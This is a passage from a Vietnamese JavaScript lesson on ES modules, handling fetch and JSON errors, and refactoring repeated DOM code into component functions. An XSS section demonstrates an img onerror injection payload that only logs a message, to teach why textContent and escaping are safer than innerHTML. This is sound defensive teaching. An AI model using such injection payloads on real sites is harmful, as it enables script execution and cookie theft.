import macDinh, { dem, tang } from "./06-dem.mjs"; <span class="tok-comment">// import được "kéo lên" đầu, chạy trước</span>

console.log("(2) mặc định:", macDinh);
console.log("(3) dem trước khi tang():", dem);
tang();
console.log("(4) dem sau khi tang():", dem, "&lt;- liên kết sống, không phải bản sao"); <span class="tok-comment">// liên kết sống, không phải bản chép</span>

try { dem = 99; } catch (loi) { console.log("(5) gán cho import:", loi.name + ": " + loi.message); }

await import("./06-dem.mjs"); <span class="tok-comment">// nhập lần nữa: KHÔNG chạy lại</span>
console.log("(6) nhập lần hai xong, vẫn chỉ có đúng một dòng [06-dem] ở trên");

console.log("(7) this ở cấp cao nhất:", this);
try { chuaKhaiBao = 5; } catch (loi) { console.log("(8) strict mode mặc định:", loi.name + ": " + loi.message); }

import * as tatCa from "./06-dem.mjs"; <span class="tok-comment">// nhập cả không gian tên</span>
console.log("(9) các tên export:", Object.keys(tatCa).join(", "));</code></pre>
<div class="out">  [06-dem] đang chạy lần đầu (và duy nhất)
(1) dòng đầu tiên của 06-chay.mjs
(2) mặc định: giá trị mặc định
(3) dem trước khi tang(): 0
(4) dem sau khi tang(): 1 &lt;- liên kết sống, không phải bản sao
(5) gán cho import: TypeError: Assignment to constant variable.
(6) nhập lần hai xong, vẫn chỉ có đúng một dòng [06-dem] ở trên
(7) this ở cấp cao nhất: undefined
(8) strict mode mặc định: ReferenceError: chuaKhaiBao is not defined
(9) các tên export: default, dem, tang</div>
<p>Đọc từng dòng, đây là bốn điều đáng nhớ:</p>
<ul>
<li><strong>Import được kéo lên đầu và chạy trước.</strong> Dòng <code>[06-dem]</code> hiện <em>trước</em> dòng "(1)", dù <code>import</code> nằm sau <code>console.log("(1)…")</code> trong tệp. Đừng đặt <code>import</code> giữa tệp rồi tưởng nó chạy "theo thứ tự đọc".</li>
<li><strong>Liên kết sống (live binding).</strong> Ở dòng (3)→(4), <code>dem</code> từ 0 thành 1 khi tệp kia gọi <code>tang()</code>. Biến nhập về <strong>không phải bản chép</strong>, mà là "cửa sổ nhìn" vào biến gốc.</li>
<li><strong>Nhưng bên nhập không được gán.</strong> Dòng (5): <code>TypeError: Assignment to constant variable.</code> Muốn đổi, phải nhờ tệp xuất cung cấp hàm (như <code>tang()</code>).</li>
<li><strong>Nhập nhiều lần chỉ chạy một lần.</strong> Dòng (6): có hai lần nhập mà chỉ một dòng <code>[06-dem]</code>. Nhờ vậy module hợp để giữ "một bản dùng chung" (kết nối, cấu hình).</li>
</ul>

<h4>Ba lỗi module bạn sẽ gặp trong tuần đầu</h4>
<p>Mình cố ý làm sai ba lần và để Chrome thật báo lỗi. Hãy nhớ mặt từng thông báo, để lần sau bạn đọc là biết sửa gì.</p>
<p><strong>Lỗi 1 — quên <code>type="module"</code></strong> (trang <code>01-thieu-type.html</code> dùng thẻ <code>&lt;script src="01-main.js"&gt;</code> thường cho tệp có <code>import</code>):</p>
<div class="out">=== 01-thieu-type.html (quên type=module) ===
console&gt; (lỗi) SyntaxError: Cannot use import statement outside a module
DOM&gt; #kq = (chưa chạy)</div>
<p><strong>Lỗi 2 — thiếu <code>./</code> ở đầu đường dẫn</strong> (<code>import … from "01-dinh-dang.js"</code>):</p>
<div class="out">=== 01-sai-duong-dan.html (thiếu ./) ===
console&gt; (lỗi) TypeError: Failed to resolve module specifier "01-dinh-dang.js". Relative references must start with either "/", "./", or "../".
DOM&gt; #kq = (chưa chạy)</div>
<p><strong>Lỗi 3 — mở bằng <code>file://</code></strong> (cùng trang <code>01-module.html</code> nhưng bấm đúp mở). Đường dẫn máy bạn trong thông báo mình đã thay bằng dấu "…":</p>
<div class="out">=== 01-module.html (mở bằng file://) ===
console&gt; (trình duyệt) Access to script at 'file://…/01-main.js' from origin 'null' has been blocked by CORS policy: Cross origin requests are only supported for protocol schemes: chrome, chrome-experimental-site-token-provider, chrome-extension, chrome-untrusted, data, http, https, isolated-app.
console&gt; (trình duyệt) Failed to load resource: net::ERR_FAILED
DOM&gt; #kq = (chưa chạy)</div>
<table>
<thead><tr><th>Thông báo (rút gọn)</th><th>Nguyên nhân</th><th>Sửa</th></tr></thead>
<tbody>
<tr><td><code>Cannot use import statement outside a module</code></td><td>Tệp có <code>import</code>/<code>export</code> nhưng thẻ script là script thường</td><td>Thêm <code>type="module"</code></td></tr>
<tr><td><code>Failed to resolve module specifier … must start with "/", "./", or "../"</code></td><td>Đường dẫn nhập viết trần như tên gói</td><td>Viết <code>./tên-tệp.js</code> (trình duyệt <strong>không tự thêm</strong> <code>./</code> và không tự thêm đuôi <code>.js</code>)</td></tr>
<tr><td><code>blocked by CORS policy … from origin 'null'</code></td><td>Mở bằng <code>file://</code></td><td>Mở qua <code>http://</code> (Live Server / <code>node serve.mjs</code>)</td></tr>
<tr><td><code>X is not defined</code> khi bấm nút có <code>onclick="X()"</code></td><td>Hàm nằm trong phạm vi module, thuộc tính <code>onclick</code> trong HTML chỉ thấy phạm vi toàn cục</td><td>Gắn bằng <code>addEventListener</code> bên trong module</td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — gọi hàm của module từ <code>onclick="…"</code> trong HTML.</strong> Cách này chạy tốt với script thường nên nhiều tài liệu cũ dạy, nhưng với module nó báo <code>ReferenceError: chao is not defined</code> (bạn vừa thấy ở output trên). Cách đúng là chọn phần tử trong module rồi <code>addEventListener</code> như ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-8-su-kien">bài 3.8</a>.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — lẫn export mặc định với export có tên.</strong> <code>export default function chao() {}</code> nhập bằng <code>import chao from …</code> (không ngoặc nhọn). <code>export function dinhDangGia() {}</code> nhập bằng <code>import { dinhDangGia } from …</code> (có ngoặc nhọn). Nhầm ngoặc nhọn thì <strong>không</strong> ra <code>undefined</code>, mà gặp một trong hai chuyện. (1) Tệp chỉ có export mặc định mà bạn viết <code>import { chao } from …</code>: trình duyệt báo ngay <code>SyntaxError: … does not provide an export named 'chao'</code>. (2) Bạn viết <code>import dinhDangGia from …</code> (không ngoặc) thì nhận <em>export mặc định</em> của tệp, tức là nhận <em>hàm khác</em> dưới cái tên bạn đặt; gọi ra sẽ chạy nhầm hàm (ví dụ nhận <code>chao</code> thay vì định dạng giá). Nếu tệp đó không có export mặc định thì cũng báo <code>SyntaxError</code>. Mẹo: ở công ty phần lớn đội thích export có tên, vì tên bị sai chính tả là báo lỗi ngay, còn export mặc định thì ai đặt tên gì cũng được.</p></div>

<h3>2. fetch: lấy JSON từ nơi khác rồi vẽ thành danh sách</h3>
<h4>JSON là gì (và vì sao hay bị sai dấu)</h4>
<p><strong>JSON</strong> (JavaScript Object Notation — ký hiệu đối tượng JavaScript) là <strong>định dạng chữ</strong> để gửi dữ liệu giữa máy với máy. Nó trông giống object trong JavaScript nhưng <strong>nghiêm khắc hơn</strong>. Bảng này là thứ bạn cần thuộc:</p>
<table>
<thead><tr><th>Luật</th><th>Object JavaScript (cho phép)</th><th>JSON (bắt buộc)</th></tr></thead>
<tbody>
<tr><td>Khoá (tên thuộc tính)</td><td><code>{ ten: "An" }</code></td><td><code>{ "ten": "An" }</code> — luôn có <strong>ngoặc kép</strong></td></tr>
<tr><td>Chuỗi</td><td><code>'An'</code> hoặc <code>"An"</code></td><td>Chỉ <code>"An"</code> (ngoặc kép)</td></tr>
<tr><td>Dấu phẩy thừa cuối cùng</td><td>Được</td><td><strong>Cấm</strong></td></tr>
<tr><td>Ghi chú (<code>//</code>)</td><td>Được</td><td><strong>Cấm</strong></td></tr>
<tr><td>Hàm, <code>undefined</code></td><td>Được</td><td>Không có</td></tr>
</tbody>
</table>
<p>Tệp dữ liệu của chúng ta, <code>02-viec.json</code> — danh sách việc của một nhóm đồ án (tên người là bịa cho vui):</p>
<pre><code class="language-json">[
  { "id": 1, "tieuDe": "Vẽ wireframe trang chủ", "nguoiLam": "Minh", "xong": true },
  { "id": 2, "tieuDe": "Dựng HTML trang đăng ký", "nguoiLam": "Lan", "xong": true },
  { "id": 3, "tieuDe": "Viết CSS responsive", "nguoiLam": "Cường", "xong": false },
  { "id": 4, "tieuDe": "Kiểm form bằng JavaScript", "nguoiLam": "Hùng", "xong": false },
  { "id": 5, "tieuDe": "Đưa lên GitHub Pages", "nguoiLam": "Lan", "xong": false }
]</code></pre>
<h4>fetch: hỏi máy chủ, nhận phiếu hẹn</h4>
<p><code>fetch(url)</code> gửi một <strong>yêu cầu</strong> (request) tới địa chỉ đó và trả về <strong>Promise</strong> (lời hứa: "kết quả sẽ đến sau"). Hình dung bạn mua trà sữa: quầy đưa <strong>tờ phiếu số 27</strong> ngay lập tức, ly trà thì đến sau. Tờ phiếu là Promise; <code>await</code> nghĩa là "đứng đợi tới khi gọi số của mình". Vì <code>fetch</code> phải đợi mạng nên mọi thứ làm với kết quả đều nằm sau <code>await</code> (xem kỹ ở <a href="/courses/web-foundations/learn?lessonSlug=wf-5-3-async-await">web-foundations bài 5.3</a>).</p>
<p>Có <strong>hai tầng</strong> đợi, đó là chỗ người mới hay lẫn: <code>await fetch(url)</code> cho ra <code>Response</code> khi máy chủ đã <em>bắt đầu</em> trả lời (có mã trạng thái, header); <code>await res.json()</code> đọc nốt thân thông điệp và <strong>phân tích JSON</strong>. Đây là mã trang <code>02-fetch.html</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 02-main.js — lấy JSON bằng fetch rồi vẽ thành danh sách</span>
const ul = document.getElementById("ds");
const trangThai = document.getElementById("trang-thai");

async function taiViec(url) {
  const res = await fetch(url);
  if (!res.ok) throw new Error("HTTP " + res.status); <span class="tok-comment">// 404/500 KHÔNG tự ném lỗi</span>
  return res.json();                                   <span class="tok-comment">// trả về Promise</span>
}

function ve(dsViec) {
  ul.replaceChildren(); <span class="tok-comment">// xoá sạch rồi vẽ lại</span>
  for (const v of dsViec) {
    const li = document.createElement("li");
    li.textContent = (v.xong ? "✅ " : "⬜ ") + v.tieuDe + " — " + v.nguoiLam; <span class="tok-comment">// textContent: an toàn</span>
    ul.append(li);
  }
}

const url = new URLSearchParams(location.search).get("ds") ?? "02-viec.json";
trangThai.textContent = "Đang tải…";
try {
  const dsViec = await taiViec(url); <span class="tok-comment">// await ở cấp cao nhất: chỉ module mới có</span>
  ve(dsViec);
  trangThai.textContent = dsViec.length === 0 ? "Chưa có việc nào." : &#96;Đã tải &#36;{dsViec.length} việc.&#96;;
} catch (loi) {
  trangThai.textContent = "Không tải được: " + loi.message;
}</code></pre>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;title&gt;A.5 — 02 fetch JSON&lt;/title&gt;
  &lt;link rel="stylesheet" href="00-chung.css"&gt;
&lt;/head&gt;
&lt;body&gt;
  &lt;h1&gt;02 — Việc của nhóm (lấy bằng fetch)&lt;/h1&gt;
  &lt;p id="trang-thai"&gt;…&lt;/p&gt;
  &lt;ul id="ds"&gt;&lt;/ul&gt;
  &lt;script type="module" src="02-main.js"&gt;&lt;/script&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<p>Điểm đáng chú ý trong mã: (a) <code>if (!res.ok) throw …</code> — lý do ở bẫy phía dưới; (b) <code>await</code> đứng ngay ở cấp cao nhất của module, không cần bọc trong hàm <code>async</code> (chỉ module mới làm được); (c) dùng <code>textContent</code> để vẽ (tiếp ở "Góc kẻ xấu"); (d) <code>try…catch</code> gom mọi kiểu lỗi vào một chỗ và báo cho người dùng.</p>
<h4>Chạy thử từng bước — bốn trạng thái của một danh sách</h4>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Tạo ba tệp</span><span class="lz-d"><code>02-viec.json</code>, <code>02-main.js</code>, <code>02-fetch.html</code> trong cùng thư mục, mở <code>/02-fetch.html</code> qua http.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Xem DevTools → Network</span><span class="lz-d">Lọc "Fetch/XHR": thấy dòng <code>02-viec.json</code>, status 200, tab Preview hiện mảng đã được trải ra. Tab Headers: <code>Content-Type</code> bắt đầu bằng <code>application/json</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Ép lỗi 404</span><span class="lz-d">Thêm <code>?ds=khong-co.json</code> vào địa chỉ. Trang báo lỗi, danh sách trống.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Ép JSON hỏng và rỗng</span><span class="lz-d"><code>?ds=02-hong.json</code> (có dấu phẩy thừa, khoá thiếu ngoặc kép) và <code>?ds=02-rong.json</code> (mảng rỗng <code>[]</code>).</span></div>
</div>
<p>Chrome thật cho kết quả sau ở bốn lần mở (bốn "trạng thái" mà trang nào lấy dữ liệu cũng phải xử lý):</p>
<div class="out">=== 02-fetch.html (200) ===
DOM&gt; #trang-thai = Đã tải 5 việc.
DOM&gt; số &lt;li&gt; = 5
DOM&gt; li đầu = ✅ Vẽ wireframe trang chủ — Minh</div>
<div class="out">=== 02-fetch.html?ds=khong-co.json (404) ===
console&gt; (trình duyệt) Failed to load resource: the server responded with a status of 404 (Not Found)
DOM&gt; #trang-thai = Không tải được: HTTP 404
DOM&gt; số &lt;li&gt; = 0
DOM&gt; li đầu = (không có)</div>
<div class="out">=== 02-fetch.html?ds=02-hong.json (JSON hỏng) ===
DOM&gt; #trang-thai = Không tải được: Expected double-quoted property name in JSON at position 59 (line 2 column 58)
DOM&gt; số &lt;li&gt; = 0
DOM&gt; li đầu = (không có)</div>
<div class="out">=== 02-fetch.html?ds=02-rong.json (mảng rỗng) ===
DOM&gt; #trang-thai = Chưa có việc nào.
DOM&gt; số &lt;li&gt; = 0
DOM&gt; li đầu = (không có)</div>
<p>Để ý thông báo JSON hỏng: trình duyệt chỉ đúng vị trí lỗi ("position 59", "line 2 column 58") và loại lỗi ("Expected double-quoted property name"). Câu chữ của thông báo <strong>khác nhau giữa các trình duyệt</strong>, nhưng ý thì như nhau. Bảng dưới là bốn trạng thái giao diện, thứ bạn sẽ gặp lại y nguyên trong React:</p>
<table>
<thead><tr><th>Trạng thái</th><th>Khi nào</th><th>Nên hiện gì</th></tr></thead>
<tbody>
<tr><td>Đang tải (loading)</td><td>Sau khi gọi <code>fetch</code>, trước khi có kết quả</td><td>"Đang tải…" hoặc khung xương (skeleton)</td></tr>
<tr><td>Lỗi (error)</td><td>Mạng đứt, 404/500, JSON hỏng</td><td>Thông báo dễ hiểu + nút thử lại; không hiện nguyên thông báo kỹ thuật cho khách</td></tr>
<tr><td>Rỗng (empty)</td><td>Thành công nhưng mảng dài 0</td><td>"Chưa có việc nào" — <strong>khác</strong> với lỗi</td></tr>
<tr><td>Có dữ liệu (success)</td><td>Mảng có phần tử</td><td>Vẽ danh sách</td></tr>
</tbody>
</table>

<h4>Ba cách fetch "thất bại" — và chỉ một cách làm promise bị từ chối</h4>
<p>Đây là kiến thức hay bị nhầm nhất. Mình dựng một máy chủ thật trong Node (cổng 18702), rồi gọi fetch tới nó ở năm tình huống. Mã:</p>
<pre><code class="language-javascript">await new Promise((xong) =&gt; may.listen(18702, "127.0.0.1", xong));
const goc = "http://127.0.0.1:18702";

<span class="tok-comment">// 1) Thành công</span>
let res = await fetch(goc + "/viec.json");
console.log("1) status:", res.status, "| ok:", res.ok, "| content-type:", res.headers.get("content-type"));
const ds = await res.json();
console.log("   JSON → mảng:", Array.isArray(ds), "| số phần tử:", ds.length, "| tieuDe đầu:", ds[0].tieuDe);

<span class="tok-comment">// 2) 404: fetch KHÔNG ném lỗi</span>
res = await fetch(goc + "/khong-co.json");
console.log("2) status:", res.status, "| ok:", res.ok, "&lt;- promise vẫn thành công! phải tự kiểm res.ok");

<span class="tok-comment">// 3) JSON hỏng: lỗi nằm ở res.json()</span>
res = await fetch(goc + "/hong.json");
console.log("3) status:", res.status, "| ok:", res.ok, "&lt;- server nói OK, nhưng nội dung hỏng");
try { await res.json(); } catch (loi) { console.log("   res.json() ném:", loi.name); }

<span class="tok-comment">// 4) Mạng đứt: không ai nghe ở cổng này</span>
try { await fetch("http://127.0.0.1:18799/viec.json"); } catch (loi) { console.log("4) fetch bị reject:", loi.name + ": " + loi.message); }

<span class="tok-comment">// 5) Hàm gọn dùng lại được</span>
async function layJson(url) {
  const r = await fetch(url);
  if (!r.ok) throw new Error("HTTP " + r.status + " khi gọi " + url);
  return r.json();
}
for (const duong of ["/viec.json", "/khong-co.json", "/hong.json"]) {
  try { const d = await layJson(goc + duong); console.log("5)", duong, "→ OK,", d.length, "phần tử"); }
  catch (loi) { console.log("5)", duong, "→ lỗi:", loi.name === "Error" ? loi.message : loi.name); }
}

may.close();</code></pre>
<div class="out">1) status: 200 | ok: true | content-type: application/json; charset=utf-8
   JSON → mảng: true | số phần tử: 5 | tieuDe đầu: Vẽ wireframe trang chủ
2) status: 404 | ok: false &lt;- promise vẫn thành công! phải tự kiểm res.ok
3) status: 200 | ok: true &lt;- server nói OK, nhưng nội dung hỏng
   res.json() ném: SyntaxError
4) fetch bị reject: TypeError: fetch failed
5) /viec.json → OK, 5 phần tử
5) /khong-co.json → lỗi: HTTP 404 khi gọi http://127.0.0.1:18702/khong-co.json
5) /hong.json → lỗi: SyntaxError</div>
<table>
<thead><tr><th>Tình huống</th><th>Promise của <code>fetch</code></th><th>Dấu hiệu</th></tr></thead>
<tbody>
<tr><td>Mạng đứt, máy chủ không chạy, bị chặn</td><td><strong>Bị từ chối</strong> (<code>TypeError</code>; chữ trong <code>message</code> tuỳ trình duyệt)</td><td>Rơi vào <code>catch</code></td></tr>
<tr><td>Máy chủ trả 404 / 500</td><td><strong>Vẫn thành công</strong></td><td><code>res.ok === false</code>, <code>res.status === 404</code></td></tr>
<tr><td>Máy chủ nói 200 nhưng thân không phải JSON hợp lệ</td><td>fetch thành công; <code>res.json()</code> bị từ chối</td><td><code>SyntaxError</code></td></tr>
</tbody>
</table>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng 404 sẽ rơi vào <code>catch</code>.</strong> Không: với HTTP, "máy chủ trả lời được" đã là thành công đối với <code>fetch</code>, kể cả khi câu trả lời là "không tìm thấy". Quên <code>if (!res.ok)</code> thì trang vẫn chạy tiếp, <code>res.json()</code> đọc thân của trang lỗi, và bạn vẽ ra một danh sách rác hoặc sinh lỗi khó hiểu ở dòng khác. Quy tắc: <strong>sau mỗi fetch, kiểm <code>res.ok</code> trước khi đọc thân</strong>. Cả ở nhà lẫn ở công ty, nên gói thành một hàm dùng lại (như hàm <code>layJson</code> ở bước 5 của đoạn mã Node trên; trong trang 02 hàm đó tên là <code>taiViec</code>).</p></div>
<div class="callout warn">Khi trang của bạn <strong>gọi sang địa chỉ khác nguồn</strong> (ví dụ trang ở <code>localhost:5500</code> gọi API ở <code>api.example.com</code>), trình duyệt chỉ cho đọc kết quả nếu máy chủ kia cho phép bằng header CORS (Cross-Origin Resource Sharing — chia sẻ tài nguyên khác nguồn). Đó là việc của <strong>phía máy chủ</strong>, không phải của <code>fetch</code>. Trong bài này mọi thứ cùng một nguồn nên chưa gặp; bạn sẽ gặp ở đồ án SWP391 khi front-end và back-end chạy ở hai cổng. Học tiếp ở <a href="/courses/web-foundations/learn?lessonSlug=wf-6-4-headers-json">web-foundations bài 6.4</a>.</div>

<h4>Góc kẻ xấu: dữ liệu từ server cũng có thể là mã độc</h4>
<p>Ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">bài 3.7</a> bạn đã biết <code>innerHTML</code> nguy hiểm khi chuỗi đến từ người dùng. Với fetch, nguồn nguy hiểm mở rộng ra: <strong>bất cứ chữ nào đến từ ngoài mã của bạn</strong> (tên người dùng nhập, bình luận, tên sản phẩm do người bán đặt) đều có thể do kẻ xấu viết. Loại tấn công này là <strong>XSS</strong> (Cross-Site Scripting — chèn mã vào trang). Vụ nổi tiếng: năm 2005, <strong>Samy Kamkar</strong> viết một đoạn mã chèn vào hồ sơ trên mạng xã hội <strong>MySpace</strong>; ai xem hồ sơ đó thì hồ sơ của họ cũng tự nhiễm và tự lan ra tiếp, rất nhanh (thường gọi là "sâu Samy"). Gốc rễ: trang hiển thị nội dung người dùng mà không lọc.</p>
<p>Ta tái hiện nhỏ trong trình duyệt. Tệp <code>02-doc.json</code> có việc thứ hai với tiêu đề là một thẻ <code>&lt;img&gt;</code> hỏng kèm <code>onerror</code> (mã sẽ chạy khi ảnh lỗi). Trang <code>02b-xss.html</code> vẽ cùng dữ liệu bằng hai cách:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 02b-xss.js — CÙNG dữ liệu, hai cách vẽ: innerHTML (nguy hiểm) và textContent (an toàn)</span>
const cach = new URLSearchParams(location.search).get("cach") ?? "an-toan";
const res = await fetch("02-doc.json");
const dsViec = await res.json();
const ul = document.getElementById("ds");

for (const v of dsViec) {
  const li = document.createElement("li");
  if (cach === "nguy-hiem") {
    li.innerHTML = "&lt;strong&gt;" + v.tieuDe + "&lt;/strong&gt; — " + v.nguoiLam; <span class="tok-comment">// ⛔ chuỗi từ ngoài vào HTML</span>
  } else {
    li.textContent = v.tieuDe + " — " + v.nguoiLam;                       <span class="tok-comment">// ✅ luôn là chữ, không là mã</span>
  }
  ul.append(li);
}</code></pre>
<div class="out">=== 02b-xss.html (textContent) ===
DOM&gt; số &lt;img&gt; trong trang = 0
DOM&gt; chữ trong li 2 = &lt;img src=x onerror="console.log('mã lạ đã chạy!')"&gt; — Kẻ xấu</div>
<div class="out">=== 02b-xss.html?cach=nguy-hiem (innerHTML) ===
console&gt; (trình duyệt) Failed to load resource: the server responded with a status of 404 (Not Found)
console&gt; mã lạ đã chạy!
DOM&gt; số &lt;img&gt; trong trang = 1
DOM&gt; chữ trong li 2 =  — Kẻ xấu</div>
<p>Với <code>textContent</code>: không có thẻ <code>&lt;img&gt;</code> nào được tạo, dòng chữ hiện nguyên văn. Với <code>innerHTML</code>: một thẻ <code>&lt;img&gt;</code> <strong>thật</strong> xuất hiện, và dòng <code>mã lạ đã chạy!</code> trong console chứng tỏ mã của kẻ xấu đã chạy trong trang của bạn (ở đời thật nó sẽ lấy cookie hoặc gửi dữ liệu đi, thay vì ghi một dòng log). Lưu ý: thẻ <code>&lt;script&gt;</code> chèn qua <code>innerHTML</code> thì trình duyệt <strong>không</strong> chạy; nên kẻ xấu dùng thẻ như <code>&lt;img onerror&gt;</code>. "Tôi đã chặn chữ script" không phải là phòng thủ.</p>
<p>Điều <code>textContent</code> làm hộ bạn, chính là "thoát ký tự đặc biệt". Xem thật bằng hàm nhỏ:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 08-thoat-html.mjs — vì sao KHÔNG nhét chuỗi lạ vào innerHTML: xem chuỗi HTML được tạo ra</span>
const tieuDe = &#96;&lt;img src=x onerror="console.log('mã lạ đã chạy!')"&gt;&#96;; <span class="tok-comment">// dữ liệu từ server/người dùng</span>

<span class="tok-comment">// Cách 1 (nguy hiểm): ghép chuỗi rồi gán innerHTML</span>
const chuoiHtml = "&lt;li&gt;&lt;strong&gt;" + tieuDe + "&lt;/strong&gt;&lt;/li&gt;";
console.log("ghép chuỗi  →", chuoiHtml);

<span class="tok-comment">// Cách 2: thoát ký tự đặc biệt — đây là việc textContent làm hộ bạn</span>
function thoatHtml(s) {
  return s.replaceAll("&amp;", "&amp;amp;").replaceAll("&lt;", "&amp;lt;").replaceAll("&gt;", "&amp;gt;").replaceAll('"', "&amp;quot;").replaceAll("'", "&amp;#39;");
}
console.log("đã thoát     →", "&lt;li&gt;&lt;strong&gt;" + thoatHtml(tieuDe) + "&lt;/strong&gt;&lt;/li&gt;");

<span class="tok-comment">// Thứ tự thay &amp; trước tiên có ý nghĩa gì?</span>
const saiThuTu = "&lt;b&gt;".replaceAll("&lt;", "&amp;lt;").replaceAll("&amp;", "&amp;amp;");
console.log("thay &amp; sau   →", saiThuTu, "&lt;- bị thoát đôi: trang sẽ hiện nguyên chữ &amp;lt;b&gt;"); <span class="tok-comment">// double-escaped: the page would show the raw text &amp;lt;b&gt;</span></code></pre>
<div class="out">ghép chuỗi  → &lt;li&gt;&lt;strong&gt;&lt;img src=x onerror="console.log('mã lạ đã chạy!')"&gt;&lt;/strong&gt;&lt;/li&gt;
đã thoát     → &lt;li&gt;&lt;strong&gt;&amp;lt;img src=x onerror=&amp;quot;console.log(&amp;#39;mã lạ đã chạy!&amp;#39;)&amp;quot;&amp;gt;&lt;/strong&gt;&lt;/li&gt;
thay &amp; sau   → &amp;amp;lt;b&gt; &lt;- bị thoát đôi: trang sẽ hiện nguyên chữ &amp;lt;b&gt;</div>
<div class="callout danger"><strong>Cách phòng:</strong> (1) mặc định dùng <code>textContent</code> / <code>createElement</code>; (2) nếu thật sự phải hiển thị HTML do người dùng viết (trình soạn thảo bài viết), phải lọc bằng thư viện chuyên dụng (ví dụ DOMPurify) chứ không tự viết regex; (3) React làm sẵn (1) khi bạn viết <code>{viec.tieuDe}</code> trong JSX; muốn chèn HTML thô bạn phải gõ hẳn <code>dangerouslySetInnerHTML</code> — cái tên là lời cảnh báo.</div>

<h3>3. Lặp mã DOM: vì sao cần "thành phần" (component)</h3>
<p>Giờ đến câu hỏi chính của bài. Tình huống: trang có <strong>ba danh sách</strong> — việc của nhóm, thành viên, tài liệu. Mỗi mục đều là "dòng có dấu tick + tên". Bạn đã biết dựng danh sách, nên bạn làm như ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-7-dom-api">bài 3.7</a> — và chép:</p>
<pre><code class="language-html">    <span class="tok-comment">// ---- Danh sách 1</span>
    const ul1 = document.getElementById("ds-viec");
    for (const v of viec) {
      const li = document.createElement("li");
      li.textContent = (v.xong ? "✅ " : "⬜ ") + v.tieuDe;
      ul1.append(li);
    }

    <span class="tok-comment">// ---- Danh sách 2: chép từ trên xuống, đổi tên biến</span>
    const ul2 = document.getElementById("ds-thanh-vien");
    for (const v of thanhVien) {
      const li = document.createElement("li");
      li.textContent = (v.xong ? "✅ " : "⬜ ") + v.tieuDe;
      ul2.append(li);
    }

    <span class="tok-comment">// ---- Danh sách 3: lại chép</span>
    const ul3 = document.getElementById("ds-tai-lieu");
    for (const v of taiLieu) {
      const li = document.createElement("li");
      li.textContent = (v.xong ? "✅ " : "⬜ ") + v.tieuDe;
      ul3.append(li);
    }</code></pre>
<div class="out">=== 03-lap-ma.html ===
DOM&gt; số &lt;li&gt; mỗi danh sách = 2, 3, 1
DOM&gt; li đầu danh sách 1 = ⬜ Viết CSS responsive</div>
<p>Chạy tốt. Nhưng hôm sau thầy bảo: "tick xong thì gạch ngang chữ". Bạn phải mở ba chỗ. Hôm sau nữa: "thêm tên người làm" — lại ba chỗ. Ta đếm bằng máy xem "chỗ dựng một dòng <code>&lt;li&gt;</code>" nằm ở mấy nơi, so sánh với phiên bản gom vào một hàm (mục tiếp theo):</p>
<div class="out">03 chép tay ba lần     | chỗ dựng &lt;li&gt;: 3
04 một hàm ViecItem    | chỗ dựng &lt;li&gt;: 1</div>
<p><strong>Lặp mã</strong> không chỉ là "dài dòng". Nó có hai tác hại cụ thể: <strong>quên sửa một chỗ</strong> (giống chuyện hàm <code>dinhDangGia</code> ở nhóm SWP391) và <strong>mỗi bản chép dần lệch nhau</strong> (bản 2 thêm một dòng, bản 3 thì không). Thuốc chữa quen thuộc là <strong>gom vào một hàm</strong> — đó chính là "thành phần" ở dạng thô nhất.</p>
<h4>Bước 1 — gom thành hàm: dữ liệu vào, phần tử ra</h4>
<p>Quy tắc dễ nhớ: <strong>một mẩu giao diện lặp lại = một hàm nhận dữ liệu, trả về phần tử</strong>. Mình đặt tên hàm viết hoa chữ đầu (<code>ViecItem</code>) — thói quen sẽ trở thành <strong>luật</strong> trong React.</p>
<pre><code class="language-javascript"><span class="tok-comment">// "Thành phần" thô: dữ liệu vào, phần tử ra</span>
function ViecItem(viec, khiDoi) {
  const li = document.createElement("li");
  if (viec.xong) li.classList.add("xong");

  const o = document.createElement("input");
  o.type = "checkbox";
  o.checked = viec.xong;
  o.addEventListener("change", () =&gt; khiDoi(viec.id));

  const ten = document.createElement("span");
  ten.className = "tieu-de";
  ten.textContent = " " + viec.tieuDe + " — " + viec.nguoiLam;

  const ghiChu = document.createElement("input");
  ghiChu.className = "ghi-chu";
  ghiChu.placeholder = "ghi chú…";

  li.append(o, ten, ghiChu);
  return li;
}

function DanhSach(dsViec, khiDoi) {
  const ul = document.createElement("ul");
  for (const v of dsViec) ul.append(ViecItem(v, khiDoi)); <span class="tok-comment">// dùng lại một hàm cho mọi dòng</span>
  return ul;
}</code></pre>
<p>Phần còn lại của tệp giữ <strong>trạng thái</strong> (state: dữ liệu thay đổi theo thời gian — ở đây là mảng <code>dsViec</code>) và có hàm <code>ve()</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// ---- trạng thái (state) + vẽ</span>
let dsViec = await (await fetch("02-viec.json")).json();
const goc = document.getElementById("goc");
const dem = document.getElementById("dem");

function doiTrangThai(id) {
  dsViec = dsViec.map((v) =&gt; (v.id === id ? { ...v, xong: !v.xong } : v)); <span class="tok-comment">// không sửa tại chỗ: tạo bản mới</span>
  ve();
}

function ve() {
  goc.replaceChildren(DanhSach(dsViec, doiTrangThai)); <span class="tok-comment">// vứt cây cũ, dựng cây mới</span>
  dem.textContent = &#96;Xong &#36;{dsViec.filter((v) =&gt; v.xong).length}/&#36;{dsViec.length}&#96;;
}

ve();</code></pre>
